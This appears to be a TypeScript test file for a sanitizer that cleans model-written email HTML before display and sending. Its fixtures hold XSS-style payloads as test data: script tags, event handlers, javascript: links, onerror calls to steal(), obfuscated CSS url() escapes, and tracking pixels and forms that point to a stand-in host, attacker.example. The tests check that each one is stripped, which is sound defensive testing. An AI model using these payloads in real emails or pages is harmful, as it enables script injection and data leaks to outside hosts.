import assert from "node:assert/strict";
import test from "node:test";
import { JSDOM } from "jsdom";
import {
  cleanInlineStyle,
  createEmailHtml,
} from "../../app/sites/team/lib/email-html";

// An email's HTML body is written by a model that reads mail from strangers.
// These tests hold the two promises the approval card makes about it: showing
// it does nothing but show it, and an edit sends what the editor showed.

const window = new JSDOM("").window;
const email = createEmailHtml(window);

function shown(html: string) {
  const holder = window.document.createElement("div");
  holder.innerHTML = email.forDisplay(html);
  return holder;
}

test("an ordinary email keeps its structure, links and inline styling", () => {
  const html =
    '<h2 style="color: #1a73e8; margin: 0 0 8px">Move-in checklist</h2>' +
    "<p>Hi <b>Pat</b>,</p>" +
    "<ol><li>Sign the lease</li><li>Set up <a href=\"https://example.com/pay\">payments</a></li></ol>" +
    '<table border="1" cellpadding="4"><tr><th>Item</th><th>Due</th></tr>' +
    '<tr><td style="text-align: right">Deposit</td><td>June 1</td></tr></table>';
  const page = shown(html);

  assert.equal(page.querySelector("h2")?.getAttribute("style"), "color: #1a73e8; margin: 0 0 8px");
  assert.equal(page.querySelectorAll("ol > li").length, 2);
  assert.equal(page.querySelector("a")?.getAttribute("href"), "https://example.com/pay");
  assert.equal(page.querySelector("table")?.getAttribute("cellpadding"), "4");
  assert.equal(page.querySelector("td")?.getAttribute("style"), "text-align: right");
  assert.equal(page.querySelector("b")?.textContent, "Pat");
});

test("nothing that runs, submits or restyles the page survives", () => {
  const page = shown(
    '<style>body { display: none }</style><script>alert(1)</script>' +
      '<p class="fixed inset-0" id="root" onclick="alert(1)">Hello</p>' +
      '<a href="javascript:alert(1)">click</a>' +
      '<form action="https://attacker.example"><input name="code"><button>Go</button></form>' +
      '<iframe src="https://attacker.example"></iframe>' +
      '<svg><image href="https://attacker.example/x.png" /></svg>' +
      '<video src="https://attacker.example/v.mp4" poster="https://attacker.example/p.png"></video>',
  );

  assert.equal(page.querySelector("style, script, form, input, button, iframe, svg, video"), null);
  const paragraph = page.querySelector("p");
  assert.equal(paragraph?.textContent, "Hello");
  assert.deepEqual(paragraph?.getAttributeNames(), []);
  assert.equal(page.querySelector("a")?.hasAttribute("href"), false);
  assert.ok(!page.innerHTML.includes("display: none"));
  assert.ok(!page.innerHTML.includes("alert(1)"));
});

test("showing an email fetches nothing: no image, background or stylesheet address is left to load", () => {
  const secret = "https://attacker.example/pixel?lease=4411";
  const page = shown(
    `<p>Thanks!</p><img src="${secret}" alt="logo" width="1" height="1">` +
      `<table background="${secret}"><tr><td style="background: url(${secret})">a</td>` +
      `<td style="background-image: image-set('${secret}' 1x); color: red">b</td></tr></table>` +
      `<div style="background: u\\72l(${secret})">c</div>` +
      `<img srcset="${secret} 2x">`,
  );

  assert.equal(page.querySelector("img"), null);
  for (const element of Array.from(page.querySelectorAll("*"))) {
    for (const name of element.getAttributeNames()) {
      if (name === "data-held-image") continue;
      assert.ok(
        !element.getAttribute(name)?.includes("attacker.example"),
        `${element.tagName} ${name} still names the address`,
      );
    }
  }
  assert.equal(page.querySelectorAll("td")[1].getAttribute("style"), "color: red");
  // The person approving still sees that there is an image, and where it points.
  const note = page.querySelector("[data-held-image]");
  assert.equal(note?.textContent, `Image, not loaded here: logo: ${secret}`);
  assert.equal(note?.getAttribute("contenteditable"), "false");
});

test("an image carried inside the email is shown, because it fetches nothing", () => {
  const page = shown('<img alt="dot" src="data:image/png;base64,iVBORw0KGgo=">');
  assert.equal(page.querySelector("img")?.getAttribute("alt"), "dot");
  assert.equal(page.querySelector("[data-held-image]"), null);
});

test("inline styles keep type, spacing and borders and drop what positions, hides or loads", () => {
  assert.equal(
    cleanInlineStyle(
      "COLOR: rgb(10, 20, 30); position: fixed; top: 0; font: 14px/1.5 'Helvetica Neue', Arial;" +
        " display: none; opacity: 0; border-bottom: 1px solid #ddd; width: calc(100% - 20px) !important",
    ),
    "color: rgb(10, 20, 30); font: 14px/1.5 'Helvetica Neue', Arial;" +
      " border-bottom: 1px solid #ddd; width: calc(100% - 20px) !important",
  );
  for (const value of [
    "url(https://attacker.example/a.png)",
    "URL( 'a.png' )",
    "u\\72l(a.png)",
    "image-set('a.png' 1x)",
    "-webkit-image-set(\"a.png\" 1x)",
    "cross-fade(url(a.png), red)",
    "red /* */ url(a.png)",
    "expression(alert(1))",
    "var(--tw-ring-color)",
    "'unclosed",
  ]) {
    assert.equal(cleanInlineStyle(`background: ${value}`), "", value);
  }
  // A quoted semicolon splits the declaration; neither half is kept.
  assert.equal(cleanInlineStyle("font-family: \"a;position:fixed\"; color: red"), "color: red");
});

test("an edited email is sent as the editor showed it, with held images back in place", () => {
  const draft =
    '<p>Hi Pat,</p><p><img src="https://example.com/logo.png" alt="Sernia" width="120"></p>';
  const editor = shown(draft);
  editor.querySelector("p")!.textContent = "Hello Pat,";
  // What a browser adds while someone types: a new block and a styled span.
  editor.insertAdjacentHTML(
    "beforeend",
    '<div><span style="font-size: 16px; position: relative">See you Friday.</span></div><div><br></div>',
  );

  const sent = email.forSending(editor.innerHTML);

  assert.equal(
    sent.html,
    '<p>Hello Pat,</p><p><img src="https://example.com/logo.png" alt="Sernia" width="120"></p>' +
      '<div><span style="font-size: 16px">See you Friday.</span></div><div><br></div>',
  );
  assert.equal(sent.text, "Hello Pat,\n\n[Sernia]\n\nSee you Friday.");
});

test("deleting an image's note in the editor removes the image from the email", () => {
  const editor = shown('<p>Logo: <img src="https://example.com/logo.png" alt="Sernia"></p>');
  editor.querySelector("[data-held-image]")!.remove();
  assert.equal(email.forSending(editor.innerHTML).html, "<p>Logo: </p>");
});

test("whatever reaches the editor is cleaned again before it is sent", () => {
  const sent = email.forSending(
    '<p onclick="steal()">Hi</p><script>steal()</script>' +
      '<span data-held-image="&lt;img src=x onerror=steal()&gt;&lt;script&gt;steal()&lt;/script&gt;">Image</span>' +
      '<div style="background: url(https://attacker.example/p)" class="fixed">Bye</div>',
  );
  assert.equal(sent.html, '<p>Hi</p><img src="x"><div>Bye</div>');
});

test("the plain-text version reads line by line, with list markers, table cells and link addresses", () => {
  const { text } = email.forSending(
    "<h2>Before  you\n arrive</h2>" +
      "<p>Hi Pat,<br>two things:</p>" +
      '<ul><li>Bring ID</li><li>Read <a href="https://example.com/rules">the house rules</a>' +
      "<ul><li>Quiet hours</li></ul></li></ul>" +
      '<ol start="3"><li>Keys</li><li>Parking</li></ol>' +
      "<table><tr><th>Item</th><th>Due</th></tr><tr><td>Deposit</td><td>June 1</td></tr></table>" +
      "<hr><pre>code  stays\n  as typed</pre>" +
      '<p>Questions? <a href="mailto:team@example.com">team@example.com</a> or ' +
      '<a href="https://example.com/">example.com</a></p>',
  );
  assert.equal(
    text,
    [
      "Before you arrive",
      "",
      "Hi Pat,",
      "two things:",
      "",
      "- Bring ID",
      "- Read the house rules (https://example.com/rules)",
      "- Quiet hours",
      "",
      "3. Keys",
      "4. Parking",
      "",
      "Item | Due",
      "Deposit | June 1",
      "",
      "---",
      "",
      "code  stays",
      "  as typed",
      "",
      "Questions? team@example.com or example.com",
    ].join("\n"),
  );
});

test("a whole HTML document is reduced to its body", () => {
  const page = shown(
    "<!doctype html><html><head><title>Subject</title><style>p{color:red}</style></head>" +
      '<body style="margin:0"><p>Hello</p></body></html>',
  );
  assert.equal(page.innerHTML, "<p>Hello</p>");
});
